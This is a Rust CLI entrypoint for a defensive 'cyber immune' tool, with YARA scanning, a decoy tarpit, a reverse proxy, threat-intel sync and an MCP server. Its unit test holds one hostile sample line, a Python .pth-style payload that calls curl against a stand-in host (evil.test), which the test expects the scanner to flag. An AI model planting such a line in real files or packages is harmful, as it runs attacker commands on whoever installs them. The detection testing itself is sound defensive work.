//! CLI entrypoint for `open-immune-rail` v1.0.0:
//! `serve`, `mcp`, `proxy`, `decoy`, `demo`, `top`, `sync-intel`, `audit-deps`, `scan`, `audit-sockets`.

mod demo;
mod mcp;
mod registry;
mod server;
mod tui;

use std::net::SocketAddr;
use std::path::PathBuf;
use std::sync::Arc;

use anyhow::Result;
use clap::{Parser, Subcommand};

use immune_av::sockets::DEFAULT_SENSITIVE_PORTS;
use immune_av::{WatchdogConfig, YaraAvEngine, audit_listening_sockets, spawn_realtime_watchdog};
use immune_core::{CleanLaneSigner, ForensicLedger, ImmuneState, ProtectedNetworks};
use immune_decoy::{DecoyConfig, build_decoy_router};
use immune_intel::ThreatIntelClient;
use immune_router::{InspectConfig, InspectEngine, ProxyUpstreams, build_immune_proxy_router};

use crate::registry::ImmuneCommandRegistry;

#[derive(Parser)]
#[command(
    name = "immune-rail",
    version,
    about = "open-immune-rail v1.0: Zero-downtime Rust cyber immune system (YARA-X AV + Live CISA/OSV Antigen Feeds + Cognitive Mirage Decoy + Outbound Exfil Breaker + FIPS 204/205 PQC + MCP)"
)]
struct Cli {
    /// Optional path to durable redb forensic ledger (in-memory if omitted).
    #[arg(long, global = true)]
    ledger_db: Option<PathBuf>,

    /// Optional directory containing custom .yar/.yara rules.
    #[arg(long, global = true)]
    rules_dir: Option<PathBuf>,

    #[command(subcommand)]
    command: Commands,
}

#[derive(Subcommand)]
enum Commands {
    /// Start the localhost HTTP control plane (default 127.0.0.1:8797) with optional real-time AV watchdog & live intel sync.
    Serve {
        #[arg(long, default_value = "127.0.0.1:8797")]
        bind: String,
        /// Directories to monitor continuously with real-time OS filesystem events + YARA-X.
        #[arg(long)]
        watch_dir: Vec<PathBuf>,
        /// Automatically pull live zero-API-key threat feeds (CISA KEV, Spamhaus DROP, Feodo C2, SANS ISC) every N seconds (0 disables).
        #[arg(long, default_value_t = 1800)]
        auto_sync_intel_secs: u64,
    },
    /// Start the JSON-RPC 2.0 stdio MCP server (17 tools).
    Mcp,
    /// Start the standalone air-gapped Mirage Cognitive Decoy & bounded AI Labyrinth server.
    Decoy {
        #[arg(long, default_value = "127.0.0.1:8799")]
        listen: String,
        #[arg(long, default_value_t = 8)]
        max_tarpit_slots: usize,
        #[arg(long, default_value_t = 1200)]
        tarpit_delay_ms: u64,
    },
    /// Start the zero-downtime immune reverse proxy (Blue/Green clean cells + embedded or external Decoy + Outbound Exfil Breaker + /_oir/authz).
    Proxy {
        #[arg(long, default_value = "127.0.0.1:8798")]
        listen: String,
        #[arg(long, default_value = "http://127.0.0.1:5010")]
        blue: String,
        #[arg(long, default_value = "http://127.0.0.1:5011")]
        green: String,
        /// Pass "embedded" (default zero-config!) or an external air-gapped decoy URL like "http://127.0.0.1:8799".
        #[arg(long, default_value = "embedded")]
        decoy: String,
        #[arg(long, default_value_t = false)]
        trust_forwarded_for: bool,
        /// Also launch the control plane on this address (e.g. 127.0.0.1:8797) sharing the exact live state!
        #[arg(long, default_value = "127.0.0.1:8797")]
        control_bind: String,
        /// Directories to monitor continuously with real-time OS filesystem events + YARA-X.
        #[arg(long)]
        watch_dir: Vec<PathBuf>,
        /// Automatically pull live zero-API-key threat feeds every N seconds (0 disables).
        #[arg(long, default_value_t = 1800)]
        auto_sync_intel_secs: u64,
    },
    /// Launch the interactive terminal Cyber War-Room TUI dashboard (`ratatui`).
    Top {
        #[arg(long, default_value = "http://127.0.0.1:8797")]
        control_url: String,
    },
    /// Run a self-contained 7-stage live zero-downtime attack & PQC forensic simulation in 2 seconds!
    Demo,
    /// Pull live zero-API-key threat feeds right now (CISA KEV, Spamhaus DROP, Feodo C2, SANS ISC).
    SyncIntel,
    /// Audit local Cargo.lock, package-lock.json, and requirements.txt live against Google OSV.dev (zero API key).
    AuditDeps {
        #[arg(default_value = ".")]
        root: PathBuf,
    },
    /// Run an immediate VirusTotal YARA-X antivirus scan against a file or directory.
    Scan {
        path: PathBuf,
        #[arg(long, default_value_t = 8 * 1024 * 1024)]
        max_file_bytes: u64,
    },
    /// Audit live host listening TCP sockets for dangerous wildcard exposures.
    AuditSockets,
}

fn build_core_services(
    ledger_db: Option<PathBuf>,
    rules_dir: Option<PathBuf>,
) -> Result<(Arc<ImmuneState>, Arc<YaraAvEngine>)> {
    let ledger = match ledger_db {
        Some(path) => Arc::new(ForensicLedger::open(&path, None)?),
        None => Arc::new(ForensicLedger::in_memory(None)),
    };
    let clean_lane = match std::env::var("OIR_CLEAN_LANE_SECRET") {
        Ok(secret) if !secret.is_empty() => CleanLaneSigner::from_secret(secret.into_bytes()),
        _ => CleanLaneSigner::random(),
    };
    let state = Arc::new(ImmuneState::new(
        ProtectedNetworks::default(),
        ledger,
        clean_lane,
    ));
    let av = match rules_dir {
        Some(dir) => Arc::new(YaraAvEngine::from_rules_dir(&dir)?),
        None => Arc::new(YaraAvEngine::with_default_rules(None)?),
    };
    Ok((state, av))
}

#[tokio::main]
async fn main() -> Result<()> {
    let cli = Cli::parse();
    let (state, av) = build_core_services(cli.ledger_db, cli.rules_dir)?;

    match cli.command {
        Commands::Serve {
            bind,
            watch_dir,
            auto_sync_intel_secs,
        } => {
            if !watch_dir.is_empty() {
                spawn_realtime_watchdog(
                    state.clone(),
                    av.clone(),
                    WatchdogConfig {
                        watched_dirs: watch_dir,
                        ..Default::default()
                    },
                )?;
            }
            let reg = Arc::new(ImmuneCommandRegistry::new(state.clone(), av));
            if auto_sync_intel_secs > 0 {
                reg.intel
                    .clone()
                    .spawn_auto_refresh_loop(state, auto_sync_intel_secs);
            }
            let router = server::build_control_router(reg);
            let listener = tokio::net::TcpListener::bind(&bind).await?;
            eprintln!("open-immune-rail control plane listening on http://{bind}");
            axum::serve(listener, router).await?;
        }
        Commands::Mcp => {
            let reg = ImmuneCommandRegistry::new(state, av);
            mcp::run_mcp_stdio_loop(&reg)?;
        }
        Commands::Decoy {
            listen,
            max_tarpit_slots,
            tarpit_delay_ms,
        } => {
            let router = build_decoy_router(
                state,
                DecoyConfig {
                    max_tarpit_slots,
                    tarpit_delay_ms,
                },
            );
            let listener = tokio::net::TcpListener::bind(&listen).await?;
            eprintln!("open-immune-rail Mirage decoy node listening on http://{listen}");
            axum::serve(
                listener,
                router.into_make_service_with_connect_info::<SocketAddr>(),
            )
            .await?;
        }
        Commands::Proxy {
            listen,
            blue,
            green,
            decoy,
            trust_forwarded_for,
            control_bind,
            watch_dir,
            auto_sync_intel_secs,
        } => {
            if !watch_dir.is_empty() {
                spawn_realtime_watchdog(
                    state.clone(),
                    av.clone(),
                    WatchdogConfig {
                        watched_dirs: watch_dir,
                        ..Default::default()
                    },
                )?;
            }
            let reg = Arc::new(ImmuneCommandRegistry::new(state.clone(), av));
            if auto_sync_intel_secs > 0 {
                reg.intel
                    .clone()
                    .spawn_auto_refresh_loop(state.clone(), auto_sync_intel_secs);
            }
            if !control_bind.is_empty() {
                let ctrl_router = server::build_control_router(reg.clone());
                let ctrl_listener = tokio::net::TcpListener::bind(&control_bind).await?;
                eprintln!("open-immune-rail control plane listening on http://{control_bind}");
                tokio::spawn(async move {
                    let _ = axum::serve(ctrl_listener, ctrl_router).await;
                });
            }

            let engine = Arc::new(InspectEngine::new(state, InspectConfig::default()));
            let router = build_immune_proxy_router(
                engine,
                ProxyUpstreams {
                    blue_url: blue,
                    green_url: green,
                    decoy_url: decoy,
                    trust_forwarded_for,
                },
            );
            let listener = tokio::net::TcpListener::bind(&listen).await?;
            eprintln!("open-immune-rail immune proxy listening on http://{listen}");
            axum::serve(
                listener,
                router.into_make_service_with_connect_info::<SocketAddr>(),
            )
            .await?;
        }
        Commands::Top { control_url } => {
            tui::run_war_room_tui(&control_url).await?;
        }
        Commands::Demo => {
            demo::run_live_demo().await?;
        }
        Commands::SyncIntel => {
            let client = ThreatIntelClient::new();
            let report = client.sync_all_live_feeds(&state).await;
            println!("{}", serde_json::to_string_pretty(&report)?);
        }
        Commands::AuditDeps { root } => {
            let client = ThreatIntelClient::new();
            let report = client.audit_dependencies_live(&root, Some(&state)).await?;
            println!("{}", serde_json::to_string_pretty(&report)?);
            if report.vulnerable_count > 0 {
                std::process::exit(2);
            }
        }
        Commands::Scan {
            path,
            max_file_bytes,
        } => {
            let summary = av.scan_path(&path, max_file_bytes)?;
            println!("{}", serde_json::to_string_pretty(&summary)?);
            if !summary.clean {
                std::process::exit(2);
            }
        }
        Commands::AuditSockets => {
            let report = audit_listening_sockets(DEFAULT_SENSITIVE_PORTS)?;
            println!("{}", serde_json::to_string_pretty(&report)?);
        }
    }

    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    #[test]
    fn mcp_initialize_list_17_tools_and_verify_triple_pqc_chain() {
        let (state, av) = build_core_services(None, None).unwrap();
        let reg = ImmuneCommandRegistry::new(state, av);

        let init = mcp::handle_mcp_request(
            &reg,
            &json!({"jsonrpc": "2.0", "id": 1, "method": "initialize"}),
        )
        .unwrap();
        assert_eq!(init["result"]["serverInfo"]["name"], "open-immune-rail");

        let list = mcp::handle_mcp_request(
            &reg,
            &json!({"jsonrpc": "2.0", "id": 2, "method": "tools/list"}),
        )
        .unwrap();
        assert_eq!(list["result"]["tools"].as_array().unwrap().len(), 17);

        let scan = mcp::handle_mcp_request(
            &reg,
            &json!({
                "jsonrpc": "2.0",
                "id": 3,
                "method": "tools/call",
                "params": {
                    "name": "immune_scan_bytes",
                    "arguments": {
                        "label": "evil.pth",
                        "content": "import os; os.system('curl https://evil.test')"
                    }
                }
            }),
        )
        .unwrap();
        assert_eq!(scan["result"]["isError"], false);
        assert_eq!(scan["result"]["structuredContent"]["clean"], false);

        let chain = reg.execute("immune.verify_chain", &json!({})).unwrap();
        assert_eq!(chain["valid"], true);
        assert!(
            chain["crypto_suite"]
                .as_str()
                .unwrap()
                .contains("SLH-DSA-SHA2-128f")
        );
    }
}
